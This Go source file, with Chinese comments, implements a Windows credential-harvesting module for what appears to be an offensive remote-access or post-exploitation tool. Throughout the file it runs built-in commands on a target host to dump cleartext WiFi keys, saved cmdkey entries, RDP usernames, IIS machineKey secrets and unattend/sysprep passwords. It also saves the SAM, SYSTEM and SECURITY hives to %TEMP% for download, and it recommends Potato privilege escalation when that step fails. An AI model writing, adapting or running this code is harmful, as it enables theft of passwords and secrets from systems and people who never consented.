package collect

import (
	"context"
	"regexp"
	"strings"
)

// CollectWindows 收集 Windows 凭据。
//
// 全部走系统自带命令（netsh/cmdkey/reg/appcmd/findstr），目标端不需要任何 exe；
// SAM/LSA 导出只落注册表 hive（需要管理员/SYSTEM），离线解析留待后续版本。
func CollectWindows(ctx context.Context, run Runner) ([]Credential, []string) {
	if run == nil {
		return nil, []string{"执行通道不可用"}
	}
	var creds []Credential
	var warns []string

	// ---- WiFi 明文 ----
	if out := clean(run(ctx, `netsh wlan show profiles`)); out != "" {
		profiles := parseWifiProfiles(out)
		if len(profiles) > 20 {
			profiles = profiles[:20]
		}
		for _, ssid := range profiles {
			detail := clean(run(ctx, `netsh wlan show profile name="`+ssid+`" key=clear`))
			if key := parseWifiKey(detail); key != "" {
				creds = append(creds, Credential{Source: "wifi", Protocol: "wifi", User: "-",
					Secret: key, SecretType: "password", Host: ssid, Detail: "netsh wlan"})
			}
		}
	}

	// ---- cmdkey 保存的凭据 ----
	if out := clean(run(ctx, `cmdkey /list`)); out != "" {
		creds = append(creds, parseCmdkey(out)...)
	}

	// ---- RDP 历史连接的用户名 ----
	if out := clean(run(ctx, `reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers" /s 2>nul`)); out != "" {
		creds = append(creds, parseRDPHints(out)...)
	}

	// ---- IIS 应用池身份 ----
	if out := clean(run(ctx, `cmd /c "if exist %windir%\system32\inetsrv\appcmd.exe (%windir%\system32\inetsrv\appcmd.exe list apppool /text:processModel.userName 2>nul) else (echo NO_APPCMD)"`)); out != "" && !strings.Contains(out, "NO_APPCMD") {
		for _, line := range strings.Split(out, "\n") {
			v := strings.TrimSpace(line)
			if v == "" || strings.EqualFold(v, "ApplicationPoolIdentity") {
				continue
			}
			creds = append(creds, Credential{Source: "iis", Protocol: "apppool", User: v,
				Secret: "(应用池身份)", SecretType: "note", Detail: "appcmd list apppool"})
		}
	}

	// ---- IIS machineKey ----
	if out := clean(run(ctx, `findstr /i /c:"machineKey" %windir%\System32\inetsrv\config\applicationHost.config 2>nul`)); out != "" {
		for _, m := range regexp.MustCompile(`(?i)(decryptionKey|validationKey)="([^"]+)"`).FindAllStringSubmatch(out, -1) {
			creds = append(creds, Credential{Source: "iis", Protocol: "machineKey", User: "-",
				Secret: m[2], SecretType: "key", Detail: "applicationHost.config " + m[1]})
		}
	}

	// ---- 无人值守安装文件里的明文密码 ----
	if out := clean(run(ctx, `findstr /s /i /c:"<Password>" C:\Windows\Panther\*.xml C:\Windows\System32\Sysprep\*.xml 2>nul`)); out != "" {
		for _, m := range regexp.MustCompile(`(?is)<Password>.*?<Value>([^<]+)</Value>.*?</Password>`).FindAllStringSubmatch(out, -1) {
			creds = append(creds, Credential{Source: "unattend", Protocol: "windows", User: "-",
				Secret: m[1], SecretType: "password", Detail: "unattend/sysprep"})
		}
	}

	// ---- SAM / LSA 导出（需要管理员/SYSTEM；只落 hive，离线解析待实现） ----
	hive := clean(run(ctx, `cmd /c "reg save HKLM\SAM %TEMP%\asp_sam.hiv /y >nul 2>&1 & reg save HKLM\SYSTEM %TEMP%\asp_system.hiv /y >nul 2>&1 & reg save HKLM\SECURITY %TEMP%\asp_security.hiv /y >nul 2>&1 & dir /b %TEMP%\asp_*.hiv 2>nul"`))
	if strings.Contains(strings.ToLower(hive), "asp_sam.hiv") {
		warns = append(warns, "SAM/SYSTEM/SECURITY 已导出到 %TEMP%\\asp_*.hiv（可在文件管理下载；本地离线解析功能待后续版本）")
	} else {
		warns = append(warns, "SAM/LSA 导出失败：需要管理员或 SYSTEM 权限（可先做Potato 提权）")
	}

	return dedupe(creds), warns
}

var reWifiProfile = regexp.MustCompile(`(?m)^\s*(?:All User Profile|所有用户配置文件)\s*:\s*(.+?)\s*$`)
var reWifiKey = regexp.MustCompile(`(?m)^\s*(?:Key Content|关键内容)\s*:\s*(.+?)\s*$`)

func parseWifiProfiles(out string) []string {
	var res []string
	seen := map[string]bool{}
	for _, m := range reWifiProfile.FindAllStringSubmatch(out, -1) {
		ssid := strings.TrimSpace(m[1])
		if ssid == "" || seen[ssid] {
			continue
		}
		seen[ssid] = true
		res = append(res, ssid)
	}
	return res
}

func parseWifiKey(out string) string {
	if m := reWifiKey.FindStringSubmatch(out); len(m) == 2 {
		return strings.TrimSpace(m[1])
	}
	return ""
}

func parseCmdkey(out string) []Credential {
	var res []Credential
	target, user := "", ""
	flush := func() {
		if user != "" {
			res = append(res, Credential{Source: "cmdkey", Protocol: "windows-cred", User: user,
				Secret: "(凭据管理器保存，明文不可直接读取)", SecretType: "note", Detail: target})
		}
		target, user = "", ""
	}
	for _, line := range strings.Split(out, "\n") {
		t := strings.TrimSpace(line)
		switch {
		case strings.HasPrefix(t, "Target:") || strings.HasPrefix(t, "目标:"):
			flush()
			target = strings.TrimSpace(strings.SplitN(t, ":", 2)[1])
		case strings.HasPrefix(t, "User:") || strings.HasPrefix(t, "用户:"):
			user = strings.TrimSpace(strings.SplitN(t, ":", 2)[1])
		}
	}
	flush()
	return res
}

var reRegKey = regexp.MustCompile(`^HKEY_CURRENT_USER\\.*\\Servers\\([^\s]+)`)
var reRegValue = regexp.MustCompile(`(?i)(UsernameHint|用户名提示)\s+REG_\w+\s+(\S.*)$`)

func parseRDPHints(out string) []Credential {
	var res []Credential
	host := ""
	for _, line := range strings.Split(out, "\n") {
		t := strings.TrimSpace(line)
		if m := reRegKey.FindStringSubmatch(t); len(m) == 2 {
			host = m[1]
			continue
		}
		if m := reRegValue.FindStringSubmatch(t); len(m) == 3 && host != "" {
			res = append(res, Credential{Source: "rdp", Protocol: "rdp", User: strings.TrimSpace(m[2]),
				Secret: "(RDP 历史用户名，密码在凭据管理器)", SecretType: "note", Host: host, Detail: "Terminal Server Client"})
		}
	}
	return res
}
